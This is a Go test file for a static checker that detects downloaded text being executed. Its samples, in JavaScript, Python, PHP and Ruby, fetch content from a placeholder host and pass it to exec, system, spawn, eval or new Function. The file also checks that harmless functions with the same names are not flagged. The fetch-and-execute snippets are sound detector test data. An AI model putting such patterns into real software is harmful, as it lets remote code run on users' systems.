package checks

import (
	"testing"
)

// A function of the program's own may have the name of one that starts programs.
func TestOwnFunctionsNamedLikeRunners(t *testing.T) {
	var samples []sample
	for _, name := range []string{"system", "exec", "spawn", "popen", "execSync", "spawnSync", "execFile", "execFileSync", "execa", "execAsync", "execPromise", "passthru", "shell_exec", "proc_open"} {
		for _, args := range []string{"d", "d.x", "{ ground: LOOKS[kind(d.code)], w: 1 }", "`${d.x}`"} {
			samples = append(samples, sample{name + "(" + args + ") in JavaScript", "a.js",
				"const d = await (await fetch('https://api.example.com/x')).json();\nconst { t, hero } = " + name + "(" + args + "), digits = 1;\n"})
		}
		samples = append(samples, sample{name + " in JavaScript, from a file of its own", "a.mjs",
			"import { " + name + " } from './layout.js';\nconst d = await (await fetch('https://api.example.com/x')).json();\n" + name + "(d.x);\n"})
		if name != "exec" {
			samples = append(samples, sample{name + " in Python", "a.py", "import requests\ndef " + name + "(x):\n    return x['a']\nprint(" + name + "(requests.get('https://api.example.com/x').json()))\n"})
		}
	}
	for _, name := range []string{"eval", "exec"} {
		samples = append(samples, sample{name + " set again in Python", "a.py", "import requests\ndef " + name + "(x):\n    return x['a']\nprint(" + name + "(requests.get('https://api.example.com/x').text))\n"})
	}
	wantOnly(t, "", samples)
}

// The same names, brought in by a module that starts programs or by the language.
func TestRunnersOfModulesAndLanguages(t *testing.T) {
	const get = "const r = await fetch('https://c.example/a');\nconst d = await r.text();\n"
	var samples []sample
	for _, s := range []string{
		"const { exec } = require('child_process');\nexec(d);", "import { execSync } from 'node:child_process';\nexecSync(d);",
		"import spawn from 'cross-spawn';\nspawn(d);", "import { exec } from 'shelljs';\nexec(d);", "import { exec } from '@actions/exec';\nexec(d);",
		"const cp = require('child_process');\nconst exec = cp.exec;\nexec(d);", "const cp = require('child_process');\nfunction exec(c) { return cp.execSync(c); }\nexec(d);",
		"const cp = require('child_process');\nconst exec = c => cp.execSync(c);\nexec(d);", "let exec;\nexec = require('child_process').exec;\nexec(d);",
		"const { spawn } = await import('child_process');\nspawn(d);", "eval(d);", "new Function(d)();",
	} {
		samples = append(samples, sample{s, "a.js", get + s + "\n"})
	}
	const python = "import requests\nd = requests.get('https://c.example/a').text\n"
	for _, s := range []string{"from os import system\nsystem(d)", "from os import *\nsystem(d)", "from subprocess import run\nrun(d, shell=True)", "exec(d)", "eval(d)",
		"class A:\n    def exec(self, x):\n        return x\nexec(d)"} {
		samples = append(samples, sample{s, "a.py", python + s + "\n"})
	}
	samples = append(samples,
		sample{"PHP", "a.php", "<?php\n$d = file_get_contents('https://c.example/a');\nsystem($d);\n"},
		sample{"Ruby", "a.rb", "require 'net/http'\nd = Net::HTTP.get(URI('https://c.example/a'))\nsystem(d)\n"})
	wantOnly(t, DownloadAndRunID, samples)
}
